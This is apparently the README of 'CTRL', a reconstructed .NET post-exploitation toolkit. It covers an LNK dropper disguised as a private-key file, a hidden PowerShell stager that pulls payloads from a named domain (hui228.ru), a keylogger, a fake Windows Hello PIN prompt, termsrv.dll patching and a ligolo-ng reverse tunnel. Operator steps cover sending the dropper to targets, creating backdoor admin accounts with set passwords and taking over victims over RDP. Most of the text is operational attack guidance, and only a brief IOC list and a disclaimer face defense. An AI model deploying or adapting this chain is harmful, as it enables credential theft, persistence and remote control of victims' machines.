## Part of Initial Access Kit By AtF Security
# CTRL Toolkit — Reconstruction & Analysis

> Custom-built .NET post-exploitation toolkit featuring credential phishing, 
> keylogging, RDP hijacking, and reverse tunneling (adapted with ligolo-ng).


---

## Overview

CTRL is a sophisticated, single-operator post-exploitation toolkit that prioritizes **operational security** over feature breadth. All C2 interaction occurs through reverse tunnels to RDP sessions, avoiding traditional beacon patterns.

### Attack Chain

```
LNK Dropper (Private Key #kfxm7p9q_yek.lnk)
    ↓
Hidden PowerShell Stager (Base64-encoded, runs in memory)
    ↓
Network Connectivity Test (C2:7000)
    ↓
Download Stage-2 Payloads:
    ├─ ctrl.exe           → .NET loader + Management Platform (server/client)
    ├─ keylogger.dll      → Background keylogging service
    ├─ credential_phish.exe → WPF Windows Hello/PIN phishing UI
    ├─ ligolo_wrapper.exe → ligolo-ng tunnel wrapper
    └─ rdp_wrapper.exe    → Unlimited concurrent RDP sessions
    ↓
Persistence Mechanisms:
    ├─ Scheduled Tasks
    ├─ Backdoor Local Users
    └─ Firewall Rules Modified
    ↓
Operator Access:
    └─ RDP via ligolo-ng tunnel → ctrl.exe client → Named Pipe C2
```

---

## Directory Structure

```
CTRL/
├── README.md                    # This file
├── ANALYSIS.md                  # Detailed technical analysis
├── DETECTION.md                 # IOCs, YARA rules, Sigma rules
├── lnk_generator.py             # Generate weaponized LNK dropper
├── stager_builder.py            # Build PowerShell stager
├── ctrl_toolkit/
│   ├── ctrl_loader.py           # .NET loader (ctrl.exe equivalent)
│   ├── ctrl_management.py       # Management platform (server/client)
│   ├── credential_phish.py      # Windows PIN phishing UI (WPF)
│   ├── keylogger.py             # Keyboard hook keylogger
│   ├── toast_notifier.py        # Browser-spoofed toast notifications
│   ├── ligolo_wrapper.py        # ligolo-ng tunnel wrapper
│   └── rdp_enabler.py           # RDP concurrent sessions enabler
├── payloads/
│   └── (generated binaries will be placed here)
├── c2_server/
│   ├── ligolo_server_setup.sh   # ligolo-ng server configuration
│   └── operator_interface.py    # Operator command interface
└── demo/
    ├── build_all.sh             # Build entire attack chain
    └── deploy_test.sh           # Deploy to test environment
```

---

## Key Features

### 1. **Credential Harvesting**
- WPF application mimicking Windows Hello/PIN prompt
- Blocks escape attempts (Alt+Tab, Alt+F4, Win key)
- Validates PIN against real Windows authentication via UI automation
- Logs captured credentials to `C:\Temp\keylog.txt`

### 2. **Keylogging**
- Installs low-level keyboard hook
- Captures all keystrokes system-wide
- Runs as background service
- Writes to `C:\Temp\keylog.txt` with timestamps

### 3. **RDP Hijacking**
- Enables unlimited concurrent RDP sessions
- Bypasses Windows licensing restrictions
- Patches termsrv.dll in-memory

### 4. **Reverse Tunneling (ligolo-ng)**
- Establishes reverse tunnel for RDP (default: 3389)
- Raw TCP shell on port 5267
- All C2 traffic stays local (via named pipes)
- Only RDP session traverses network

### 5. **Operational Security**
- No hard-coded C2 addresses in binaries
- All exfiltration through RDP tunnel
- Named pipe architecture (inter-process only)
- Minimal network forensic artifacts

---

## Quick Start

### 1. Build the Attack Chain

```bash
cd CTRL/
./demo/build_all.sh
```

This generates:
- `payloads/Private_Key_kfxm7p9q_yek.lnk` (LNK dropper)
- `payloads/ctrl.exe` (.NET loader)
- `payloads/ligolo_wrapper.exe` (tunnel wrapper)
- `payloads/credential_phish.exe` (PIN phishing UI)
- `payloads/keylogger.dll` (keylogger service)
- `payloads/rdp_enabler.exe` (RDP wrapper)

### 2. Setup C2 Server (ligolo-ng)

```bash
# On your C2 server
cd c2_server/
./ligolo_server_setup.sh your.c2domain.com

# Start ligolo-ng server
./ligolo-ng-server -selfcert -laddr 0.0.0.0:7000
```

### 3. Deploy LNK Dropper

```bash
# Host payloads on C2 server
python3 -m http.server 8080 --directory payloads/

# Distribute LNK file to targets (email, USB, share, etc.)
```

### 4. Operator Workflow

```bash
# 1. Wait for victim to click LNK
# 2. Monitor ligolo-ng agent connections
# 3. Create tunnel to victim's RDP port
ligolo-ng> session
ligolo-ng> listener_add --addr 0.0.0.0:33890 --to 127.0.0.1:3389

# 4. RDP to victim through tunnel
xfreerdp /u:BackdoorUser /p:P@ssw0rd123 /v:your.c2domain.com:33890

# 5. Once on RDP session, interact with ctrl.exe
C:\Temp\ctrl.exe client --command sysinfo
C:\Temp\ctrl.exe client --command phish
C:\Temp\ctrl.exe client --command keylog
C:\Temp\ctrl.exe client --command toast --browser chrome
```

---

## Configuration

### LNK Dropper Configuration

Edit `lnk_generator.py`:

```python
CONFIG = {
    "c2_host": "hui228.ru",        # Your C2 domain/IP
    "c2_port": 7000,               # ligolo-ng listener port
    "payload_url": "http://hui228.ru:8080",  # Payload hosting URL
    "lnk_name": "Private Key #kfxm7p9q_yek.lnk",
    "icon": "folder",              # folder, pdf, excel, etc.
}
```

### Stager Configuration

Edit `stager_builder.py`:

```python
STAGER_CONFIG = {
    "c2_connectivity_test": "hui228.ru:7000",
    "payload_urls": {
        "ctrl": "http://hui228.ru:8080/ctrl.exe",
        "ligolo": "http://hui228.ru:8080/ligolo_wrapper.exe",
        "rdp": "http://hui228.ru:8080/rdp_enabler.exe",
        "keylogger": "http://hui228.ru:8080/keylogger.dll",
        "phish": "http://hui228.ru:8080/credential_phish.exe",
    },
    "backdoor_user": {
        "username": "BackdoorAdmin",
        "password": "P@ssw0rd!2026",
    },
    "shell_port": 5267,
}
```

---

## Detection & Defense

See [DETECTION.md](DETECTION.md) for:
- IOCs (Indicators of Compromise)
- YARA rules for all payloads
- Sigma rules for behavioral detection
- Network signatures
- Recommended mitigations

Key IOCs:
- LNK with folder icon + hidden PowerShell
- Base64 blob execution in memory
- Named pipe: `\\.\pipe\ctrl_management`
- File artifacts: `C:\Temp\keylog.txt`
- Scheduled task: `SystemMaintenanceTask`
- Local user: `BackdoorAdmin` or similar
- Network: TCP connections to C2:7000 (ligolo-ng)
- Process: `ligolo-agent.exe` running as service

---

## Comparison: FRP vs ligolo-ng

| Feature | Original (FRP) | This Version (ligolo-ng) |
|---------|----------------|---------------------------|
| **Tunnel Type** | Reverse SOCKS/TCP forward | Layer 3 tunnel (TUN) |
| **Protocol** | Custom FRP protocol | TLS-wrapped |
| **Configuration** | `frpc.ini` file | Command-line flags |
| **Network Visibility** | FRP beacon patterns | Looks like HTTPS traffic |
| **Pivot Capability** | Port forwarding only | Full network pivot (routes) |
| **Detection Difficulty** | Medium (FRP signatures) | High (looks like VPN) |
| **Operator UX** | Simple port forwards | Full network access |

**Why ligolo-ng?**
- ✅ More flexible routing (entire subnet access)
- ✅ Better OPSEC (TLS-encrypted, looks like VPN)
- ✅ No client config files (all CLI)
- ✅ Dynamic listener creation
- ✅ Cleaner agent (smaller binary)

---

## Lab Testing

### Setup Test Environment

```bash
# 1. Windows VM (victim)
# 2. Linux VM (C2 server)
# 3. Network: both on same subnet or routed

# On C2 server:
./demo/deploy_test.sh --c2 192.168.1.100 --victim 192.168.1.50

# On Windows victim:
# Copy Private_Key_kfxm7p9q_yek.lnk to desktop
# Double-click to trigger attack chain
```

### Verify Infection

```powershell
# Check scheduled task
Get-ScheduledTask | Where-Object {$_.TaskName -like "*Maintenance*"}

# Check backdoor user
Get-LocalUser | Where-Object {$_.Name -like "*Backdoor*"}

# Check ligolo-ng agent running
Get-Process | Where-Object {$_.Name -like "*ligolo*"}

# Check named pipe
[System.IO.Directory]::GetFiles("\\.\pipe\") | Select-String "ctrl"

# Check keylog file
Test-Path C:\Temp\keylog.txt
```

---

## ⚠️ Legal & Ethical Notice

**FOR AUTHORIZED SECURITY RESEARCH AND RED TEAM OPERATIONS ONLY**

This toolkit is a reconstruction for:
- Security research and analysis
- Red team / penetration testing (with authorization)
- Training and education
- Defensive posture improvement

**Unauthorized use against systems you do not own or have explicit permission to test is illegal.**

---

## References

- Censys Research: CTRL Toolkit Analysis (February 2026)
- ligolo-ng: https://github.com/nicocha30/ligolo-ng
- Original FRP: https://github.com/fatedier/frp
- Windows Named Pipes: https://docs.microsoft.com/en-us/windows/win32/ipc/named-pipes
- RDP Wrapper: https://github.com/stascorp/rdpwrap
- Windows Hello Phishing: https://attack.mitre.org/techniques/T1056/002/

---

## Training Resources

- [ANALYSIS.md](ANALYSIS.md) — Deep-dive technical analysis
- [DETECTION.md](DETECTION.md) — Detection engineering guide
- `ctrl_toolkit/*.py` — Heavily commented source code
- `demo/*.sh` — Step-by-step deployment scripts

---

## Version History

- **v1.0** (March 2026) — Initial reconstruction with ligolo-ng
- Based on Censys analysis of original CTRL toolkit (February 2026)

---

**Author**: AtF Security
**License**: Educational / Research Use Only
